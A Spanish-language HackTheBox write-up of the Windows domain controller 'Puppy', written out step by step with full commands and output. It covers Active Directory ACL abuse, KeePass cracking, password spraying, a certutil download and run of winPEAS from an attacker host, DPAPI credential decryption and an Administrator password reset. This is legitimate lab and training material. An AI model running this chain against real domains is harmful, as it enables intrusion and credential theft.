---
icon: windows
---

# Puppy

### Resumen

#### Detalles

| Campo                 | Detalle       |
| --------------------- | ------------- |
| **Nombre**            | Puppy         |
| **Sistema Operativo** | Windows       |
| **Plataforma**        | HackTheBox    |
| **Fecha**             | 19/12/2026    |
| **IP Objetivo**       | 10.129.232.75 |

#### Executive Summary

La máquina **Puppy** es un Controlador de Dominio de `puppy.htb` que se comprometió por completo partiendo de las credenciales iniciales del usuario `levi.james`. Este usuario, a través del grupo `HR`, tenía permiso **GenericWrite** sobre el grupo `DEVELOPERS`, lo que permitió añadirse a él y acceder al recurso compartido `DEV`. Ahí se encontró una base de datos **KeePass** (`recovery.kdbx`) protegida con una contraseña débil que se crackeó con `rockyou.txt`.

Una de las contraseñas guardadas en KeePass era válida para `ant.edwards`, miembro de `SENIOR DEVS`, grupo con **GenericAll** sobre `adam.silver`. Se reseteó la contraseña de `adam.silver`, se habilitó de nuevo su cuenta (estaba deshabilitada) y se obtuvo acceso por WinRM.

Desde esa sesión, un backup de la web en `C:\Backups` reveló la contraseña de `steph.cooper` en un fichero de configuración LDAP. Con ese usuario se descifraron sus credenciales guardadas con **DPAPI**, que contenían la contraseña de `steph.cooper_adm`, miembro de `Administrators`. Con ella se reseteó la contraseña de `Administrator` y se obtuvo acceso como **Administrator**.

**Impacto:** compromiso total del dominio, incluyendo acceso como Administrator, debido a ACLs mal delegadas, contraseñas débiles y reutilizadas, credenciales en texto plano dentro de un backup y credenciales de una cuenta administrativa guardadas en el perfil de un usuario sin privilegios.

#### Técnicas

* RPC Enumeration
* Active Directory Enumeration
* SMB Enumeration
* ACL Abuse (GenericWrite, GenericAll, AllExtendedRights)
* Password Cracking (keepass2john, john)
* Password Spraying
* Remote Access (WinRM)
* Credential Disclosure (nms-auth-config.xml.bak)
* DPAPI Credential Extraction (dpapi.py)

### Information Gathering

#### Port Scanning

##### TCP

Port discovering

```bash
sudo nmap -sS -Pn -n --min-rate 5000 -p- -vv 10.129.232.75 -oG allPorts
```

Detección de servicios y versiones de los puertos descubiertos

```bash
nmap -sCV -Pn -n -v -p53,88,111,135,139,389,445,464,593,636,2049,3260,3268,3269,5985,9389,49664,49667,49669,49676,49691,56466 10.129.232.75 -oG allServices
```

| Puerto     | Servicio     | Versión                                                                                    |
| ---------- | ------------ | ------------------------------------------------------------------------------------------ |
| 53/tcp     | domain       | Simple DNS Plus                                                                            |
| 88/tcp     | kerberos-sec | Microsoft Windows Kerberos                                                                 |
| 111/tcp    | rpcbind      | 2-4 (RPC #100000)                                                                          |
| 135/tcp    | msrpc        | Microsoft Windows RPC                                                                      |
| 139/tcp    | netbios-ssn  | Microsoft Windows netbios-ssn                                                              |
| 389/tcp    | ldap         | Microsoft Windows Active Directory LDAP (Domain: PUPPY.HTB, Site: Default-First-Site-Name) |
| 445/tcp    | microsoft-ds |                                                                                            |
| 464/tcp    | kpasswd5     |                                                                                            |
| 593/tcp    | ncacn\_http  | Microsoft Windows RPC over HTTP 1.0                                                        |
| 636/tcp    | tcpwrapped   |                                                                                            |
| 2049/tcp   | nlockmgr     | 1-4 (RPC #100021)                                                                          |
| 3260/tcp   | iscsi        |                                                                                            |
| 3268/tcp   | ldap         | Microsoft Windows Active Directory LDAP (Domain: PUPPY.HTB, Site: Default-First-Site-Name) |
| 3269/tcp   | tcpwrapped   |                                                                                            |
| 5985/tcp   | http         | Microsoft HTTPAPI httpd 2.0 (SSDP/UPnP)                                                    |
| 9389/tcp   | mc-nmf       | .NET Message Framing                                                                       |
| 49664+/tcp | msrpc        | Microsoft Windows RPC                                                                      |

El conjunto DNS + Kerberos + LDAP + SMB identifica la máquina como Controlador de Dominio de `puppy.htb` (`dc.puppy.htb`).

#### Enumeration

La máquina se plantea como un pentest con credenciales iniciales: `levi.james:KingofAkron2025!`

##### SMB / RPC

Se enumeraron los usuarios y grupos del dominio con `rpcclient`.

```bash
rpcclient -U 'levi.james%KingofAkron2025!' 10.129.232.75
```

```
rpcclient $> enumdomusers
user:[Administrator] rid:[0x1f4]
user:[Guest] rid:[0x1f5]
user:[krbtgt] rid:[0x1f6]
user:[levi.james] rid:[0x44f]
user:[ant.edwards] rid:[0x450]
user:[adam.silver] rid:[0x451]
user:[jamie.williams] rid:[0x452]
user:[steph.cooper] rid:[0x453]
user:[steph.cooper_adm] rid:[0x457]

rpcclient $> enumdomgroups
...
group:[HR] rid:[0x454]
group:[SENIOR DEVS] rid:[0x455]
group:[DEVELOPERS] rid:[0x459]
```

**Usuarios enumerados** (guardados en `users.txt`):

* Administrator
* levi.james
* ant.edwards
* adam.silver
* jamie.williams
* steph.cooper
* steph.cooper\_adm

Además de los grupos por defecto, destacan tres grupos no estándar: `HR`, `SENIOR DEVS` y `DEVELOPERS`.

Se listaron los recursos compartidos con el usuario inicial.

```bash
nxc smb 10.129.232.75 -u 'levi.james' -p 'KingofAkron2025!' --shares
```

```
Share           Permissions            Remark
-----           -----------            ------
ADMIN$                                 Remote Admin
C$                                     Default share
DEV                                    DEV-SHARE for PUPPY-DEVS
IPC$            READ                   Remote IPC
NETLOGON        READ                   Logon server share
SYSVOL          READ                   Logon server share
```

* El recurso `DEV` ("DEV-SHARE for PUPPY-DEVS") no era accesible para `levi.james`
* Se revisó `SYSVOL` de forma recursiva sin encontrar nada relevante (el fichero `UltFsQYRGg.txt` de la raíz estaba vacío)

##### Kerberos

Se intentó AS-REP Roasting contra la lista de usuarios sin éxito.

```bash
GetNPUsers.py puppy.htb/ -request -usersfile users.txt -dc-ip 10.129.232.75
```

```
[-] User ant.edwards doesn't have UF_DONT_REQUIRE_PREAUTH set
[-] Kerberos SessionError: KDC_ERR_CLIENT_REVOKED(Clients credentials have been revoked)
[-] User jamie.williams doesn't have UF_DONT_REQUIRE_PREAUTH set
[-] User steph.cooper doesn't have UF_DONT_REQUIRE_PREAUTH set
[-] User steph.cooper_adm doesn't have UF_DONT_REQUIRE_PREAUTH set
```

(El error `KDC_ERR_CLIENT_REVOKED` corresponde a `adam.silver`, cuya cuenta estaba deshabilitada, como se confirma más adelante)

Tampoco había usuarios con SPN para Kerberoasting.

```bash
GetUserSPNs.py -dc-ip 10.129.232.75 puppy.htb/levi.james:'KingofAkron2025!' -request
```

```
No entries found!
```

##### iSCSI

Se intentó descubrir targets iSCSI en el puerto 3260 sin éxito.

```bash
sudo iscsiadm -m discovery -t sendtargets -p puppy.htb:3260
```

```
iscsiadm: No portals found
```

##### LDAP / BloodHound

Se buscaron los objetos sobre los que `levi.james` tenía permisos de escritura.

```bash
bloodyAD -u 'levi.james' -p 'KingofAkron2025!' -d puppy.htb --host 10.129.232.75 get writable
```

```
distinguishedName: CN=DEVELOPERS,DC=PUPPY,DC=HTB
permission: WRITE
```

Se recolectó la información del dominio para BloodHound.

```bash
rusthound-ce -d puppy.htb -u 'levi.james' -p 'KingofAkron2025!' -c All -z -i 10.129.232.75
```

<figure><img src="../../../.gitbook/assets/BloodHound levi.james GenericWrite DEVELOPERS.png" alt="BloodHound levi.james GenericWrite DEVELOPERS"><figcaption><p>levi.james es miembro de HR, que tiene GenericWrite sobre DEVELOPERS</p></figcaption></figure>

**Resultado:** `levi.james` pertenece al grupo `HR`, que tiene **GenericWrite** sobre el grupo `DEVELOPERS`. Esto permite añadirse al grupo y, previsiblemente, acceder al recurso `DEV`.

### Explotación

#### Foothold

* **Vulnerabilidades:** ACL Abuse (`GenericWrite` sobre `DEVELOPERS`) > Weak KeePass Master Password + Password Reuse > ACL Abuse (`GenericAll` sobre `adam.silver`)
* **Exploit:** `net rpc`, `smbclient`, `keepass2john`, `john`, `keepassxc-cli`, `nxc`, `bloodyAD`, `evil-winrm-py`
* **Procedimiento:**

1. **Se añade `levi.james` al grupo `DEVELOPERS`**: el permiso GenericWrite heredado de `HR` permite modificar los miembros del grupo.

```bash
net rpc group addmem "DEVELOPERS" "levi.james" -U "puppy.htb"/"levi.james"%'KingofAkron2025!' -S "dc.puppy.htb"
```

2. **Se accede al recurso `DEV`**: como miembro de `DEVELOPERS`, ya se puede listar el recurso, que contiene una base de datos KeePass.

```bash
smbclient '\\10.129.232.75\DEV' -U 'levi.james%KingofAkron2025!'
```

```
smb: \> ls
  KeePassXC-2.7.9-Win64.msi
  Projects/
  recovery.kdbx

smb: \> get recovery.kdbx
```

Se obtuvo el fichero: `recovery.kdbx` (el directorio `Projects/` estaba vacío)

3. **Se crackea la contraseña maestra de KeePass con `rockyou.txt`**: la base de datos es formato KDBX 4 (versión `40000`), que solo admiten las versiones recientes de `keepass2john`, por lo que fue necesario actualizar john.

```bash
keepass2john recovery.kdbx > keepass.txt
john keepass.txt --wordlist=/usr/share/wordlists/rockyou.txt
```

```
liverpool        (recovery)
```

Se obtuvo la contraseña maestra: `liverpool`

4. **Se extraen las contraseñas de la base de datos**: su descripción ("recover AD members, incase of lost credentials") indica que guarda credenciales de usuarios del dominio.

```bash
keepassxc-cli open recovery.kdbx
```

```
recovery> ls
JAMIE WILLIAMSON
ADAM SILVER
ANTONY C. EDWARDS
STEVE TUCKER
SAMUEL BLAKE

recovery> show "JAMIE WILLIAMSON" -a Password
JamieLove2025!
recovery> show "ADAM SILVER" -a Password
HJKL2025!
recovery> show "ANTONY C. EDWARDS" -a Password
Antman2025!
recovery> show "STEVE TUCKER" -a Password
Steve2025!
recovery> show "SAMUEL BLAKE" -a Password
ILY2025!
```

Se guardan las 5 contraseñas en `passwords.txt`.

5. **Password Spraying**: se prueban todas las contraseñas con todos los usuarios del dominio.

```bash
nxc smb 10.129.232.75 -u users.txt -p passwords.txt --continue-on-success
```

```
[+] PUPPY.HTB\ant.edwards:Antman2025!
```

_Credenciales obtenidas:_ `ant.edwards:Antman2025!`

6. **Se identifica GenericAll sobre `adam.silver`**: en BloodHound, `ant.edwards` pertenece a `SENIOR DEVS`, grupo con control total sobre `adam.silver`.

<figure><img src="../../../.gitbook/assets/BloodHound ant.edwards GenericAll adam.silver.png" alt="BloodHound ant.edwards GenericAll adam.silver"><figcaption><p>ant.edwards es miembro de SENIOR DEVS, que tiene GenericAll sobre adam.silver</p></figcaption></figure>

7. **Se resetea la contraseña de `adam.silver`**:

```bash
net rpc password "Adam.Silver" "Password123@" -U "PUPPY.HTB"/"Ant.Edwards"%'Antman2025!' -S "DC.PUPPY.HTB"
nxc smb 10.129.232.75 -u Adam.Silver -p 'Password123@'
```

```
[-] PUPPY.HTB\Adam.Silver:Password123@ STATUS_ACCOUNT_DISABLED
```

La contraseña se cambió, pero la cuenta estaba deshabilitada.

8. **Se habilita la cuenta de `adam.silver`**: GenericAll también permite modificar su `userAccountControl` y quitar el flag `ACCOUNTDISABLE`.

```bash
bloodyAD --host 10.129.232.75 -d PUPPY.HTB -u Ant.Edwards -p 'Antman2025!' remove uac Adam.Silver -f ACCOUNTDISABLE
nxc winrm 10.129.232.75 -u Adam.Silver -p 'Password123@'
```

```
[+] PUPPY.HTB\Adam.Silver:Password123@ (Pwn3d!)
```

9. **Se accede por WinRM como `adam.silver`**:

```bash
evil-winrm-py -i 10.129.232.75 -u 'Adam.Silver' -p 'Password123@'
```

* **Evidencia:** (`user.txt`)

<figure><img src="../../../.gitbook/assets/user.txt como adam.silver.png" alt="user.txt como adam.silver"><figcaption><p>Sesión WinRM como adam.silver y flag user.txt</p></figcaption></figure>

#### Privesc

* **Vulnerabilidades:** Credential Disclosure (contraseña de `steph.cooper` en un backup de la web) > DPAPI Credential Extraction (credenciales de `steph.cooper_adm` guardadas en el perfil de `steph.cooper`) > ACL Abuse (`AllExtendedRights` sobre `Administrator`)
* **Exploit:** `evil-winrm-py`, `winPEAS`, `dpapi.py`, `net rpc`
* **Procedimiento:**

1. **Se descarga un backup de la web**: en `C:\Backups` hay un zip con una copia del sitio.

```powershell
ls
```

```
-a----          3/8/2025   8:22 AM        4639546 site-backup-2024-12-30.zip
```

```powershell
download site-backup-2024-12-30.zip content/files
```

2. **Se revisa el contenido del backup**: dentro de `puppy/` hay un fichero `nms-auth-config.xml.bak` con la configuración de un bind LDAP, que incluye la contraseña de `steph.cooper` en texto plano.

<figure><img src="../../../.gitbook/assets/nms-auth-config.xml.bak.png" alt="nms-auth-config.xml.bak"><figcaption><p>Contraseña de steph.cooper en nms-auth-config.xml.bak</p></figcaption></figure>

_Credenciales obtenidas:_ `steph.cooper:ChefSteph2025!`

3. **Se validan las credenciales**: son válidas para `steph.cooper`, y no se reutilizan en `steph.cooper_adm`.

```bash
nxc smb 10.129.232.75 -u 'steph.cooper' -p 'ChefSteph2025!'
nxc smb 10.129.232.75 -u 'steph.cooper_adm' -p 'ChefSteph2025!'
```

```
[+] PUPPY.HTB\steph.cooper:ChefSteph2025!
[-] PUPPY.HTB\steph.cooper_adm:ChefSteph2025! STATUS_LOGON_FAILURE
```

4. **Se accede por WinRM como `steph.cooper` y se ejecuta winPEAS**: el usuario no tiene privilegios relevantes, así que se enumera el sistema con winPEAS (descargado con `certutil`).

```bash
evil-winrm-py -i 10.129.232.75 -u 'steph.cooper' -p 'ChefSteph2025!'
```

```powershell
certutil -f -urlcache http://10.10.14.60:8000/winPEASany.exe winPEASany.exe
./winPEASany.exe log=winpeas_output.txt
download winpeas_output.txt content/files/
```

winPEAS detectó una master key de DPAPI y dos ficheros de credenciales protegidos con ella en el perfil de `steph.cooper`.

<figure><img src="../../../.gitbook/assets/winPEAS DPAPI master keys y credential files.png" alt="winPEAS DPAPI master keys y credential files"><figcaption><p>Master key y credential files DPAPI de steph.cooper detectados por winPEAS</p></figcaption></figure>

5. **Se descargan la master key y los credential files**:

```powershell
download C:\Users\steph.cooper\AppData\Roaming\Microsoft\Protect\S-1-5-21-1487982659-1829050783-2281216199-1107\556a2412-1275-4ccf-b721-e6a0b4f90407 files/dp/
download C:\Users\steph.cooper\AppData\Local\Microsoft\Credentials\DFBE70A7E5CC19A398EBF1B96859CE5D files/dp/
download C:\Users\steph.cooper\AppData\Roaming\Microsoft\Credentials\C8D69EBE9A43E9DEBF6B5FBD48B521B9 files/dp/
```

6. **Se descifra la master key**: con la contraseña del usuario y su SID (`S-1-5-21-1487982659-1829050783-2281216199-1107`, que también aparece en la ruta de la master key) se descifra la master key de DPAPI.

```bash
dpapi.py masterkey -file 556a2412-1275-4ccf-b721-e6a0b4f90407 -password 'ChefSteph2025!' -sid 'S-1-5-21-1487982659-1829050783-2281216199-1107'
```

```
Decrypted key with User Key (MD4 protected)
Decrypted key: 0xd9a570722fbaf7149f9f9d691b0e137b7413c1414c452f9c77d6d8a8ed9efe3ecae990e047debe4ab8cc879e8ba99b31cdb7abad28408d8d9cbfdcaf319e9c84
```

7. **Se descifra el credential file**:

```bash
dpapi.py credential -key 0xd9a570722fbaf7149f9f9d691b0e137b7413c1414c452f9c77d6d8a8ed9efe3ecae990e047debe4ab8cc879e8ba99b31cdb7abad28408d8d9cbfdcaf319e9c84 -file C8D69EBE9A43E9DEBF6B5FBD48B521B9
```

```
[CREDENTIAL]
Type        : 0x00000002 (CRED_TYPE_DOMAIN_PASSWORD)
Target      : Domain:target=PUPPY.HTB
Username    : steph.cooper_adm
Unknown     : FivethChipOnItsWay2025!
```

_Credenciales obtenidas:_ `steph.cooper_adm:FivethChipOnItsWay2025!`

8. **Se identifican los permisos de `steph.cooper_adm`**: es miembro de `Administrators`, grupo con `WriteDacl`, `WriteOwner`, `AllExtendedRights` y `GenericWrite` sobre `Administrator`.

<figure><img src="../../../.gitbook/assets/BloodHound steph.cooper_adm Administrators.png" alt="BloodHound steph.cooper_adm Administrators"><figcaption><p>steph.cooper_adm es miembro de Administrators, con control sobre el usuario Administrator</p></figcaption></figure>

9. **Se resetea la contraseña de `Administrator`**: `AllExtendedRights` incluye el derecho de forzar el cambio de contraseña.

```bash
net rpc password "Administrator" "Password123@" -U "PUPPY.HTB"/"steph.cooper_adm"%'FivethChipOnItsWay2025!' -S "DC.PUPPY.HTB"
evil-winrm-py -i 10.129.232.75 -u 'Administrator' -p 'Password123@'
```

* **Evidencia:** (`root.txt`)

<figure><img src="../../../.gitbook/assets/root.txt como Administrator.png" alt="root.txt como Administrator"><figcaption><p>Sesión WinRM como Administrator y flag root.txt</p></figcaption></figure>

#### Notes

* Hay que añadir `puppy.htb` y `dc.puppy.htb` al `/etc/hosts`
* Con una versión antigua de john, `keepass2john` falla con `File version '40000' is currently not supported!`; hay que actualizar john a la última versión
* En la sesión de `steph.cooper`, `wget` parecía descargar `winPEASany.exe` pero el fichero desaparecía al momento (escribir ficheros con `echo` sí funcionaba); con `certutil -f -urlcache` la descarga funcionó
